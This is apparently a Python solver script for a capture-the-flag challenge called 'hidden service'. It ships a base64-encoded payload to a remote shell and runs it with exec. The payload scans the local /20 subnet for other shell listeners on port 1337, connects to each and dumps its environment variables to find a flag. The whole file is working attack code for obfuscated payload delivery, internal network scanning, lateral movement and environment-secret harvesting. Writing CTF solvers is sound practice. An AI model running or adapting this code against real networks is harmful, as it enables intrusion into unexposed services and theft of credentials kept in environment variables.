#!/usr/bin/env python3
# Solver for "hidden service" (Daily AlpacaHack, May 2026).
# Public service: socat on TCP 1337 exec'ing sh. The flag lives in a second,
# unpublished compose service with a random name (FLAG env). Its name is not
# guessable, but it is reachable on the same compose bridge network, so we
# scan the local /20 from inside the public shell for other 1337 listeners,
# open a shell there and read its environment.
#
# Protocol: this script writes commands to stdout (-> remote sh stdin) and
# reads remote output from stdin. Flag line is printed to stderr.
import base64
import re
import sys

PAYLOAD = r'''
import socket, ipaddress, concurrent.futures
def my_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("10.255.255.255", 1))
        return s.getsockname()[0]
    except Exception:
        return socket.gethostbyname(socket.gethostname())
    finally:
        s.close()
def grab(a):
    try:
        s = socket.create_connection((str(a), 1337), timeout=0.5)
    except Exception:
        return None
    try:
        s.settimeout(2.0)
        s.sendall(b"echo ZZ$((6*7))ZZ; env; echo YY$((6*7))YY\n")
        data = b""
        while b"YY42YY" not in data:
            chunk = s.recv(65536)
            if not chunk:
                break
            data += chunk
        return str(a), data.decode(errors="replace")
    except Exception as e:
        return str(a), "ERR " + repr(e)
    finally:
        s.close()
net = ipaddress.ip_network(my_ip() + "/20", strict=False)
with concurrent.futures.ThreadPoolExecutor(128) as ex:
    for r in ex.map(grab, net.hosts()):
        if r is None:
            continue
        addr, out = r
        for line in out.splitlines():
            if "FLAG=" in line:
                print("HIT " + addr + " " + line.strip(), flush=True)
print("__DO" + "NE__", flush=True)
'''

FLAG_RE = re.compile(r"FLAG=(Alpaca\{[^}\r\n]*\})")


def main():
    b64 = base64.b64encode(PAYLOAD.encode()).decode()
    cmd = "python3 -c \"import base64;exec(base64.b64decode('%s'))\"\n" % b64
    sys.stdout.write(cmd)
    sys.stdout.flush()
    buf = ""
    while True:
        line = sys.stdin.readline()
        if not line:
            break
        buf += line
        if "__DO" + "NE__" in buf:
            break
    m = FLAG_RE.search(buf)
    if m:
        sys.stderr.write("FLAG=" + m.group(1) + "\n")
        sys.stderr.flush()
    else:
        sys.stderr.write("flag not found; remote tail:\n" + buf[-2000:] + "\n")
    sys.stdout.write("exit\n")
    sys.stdout.flush()


if __name__ == "__main__":
    main()
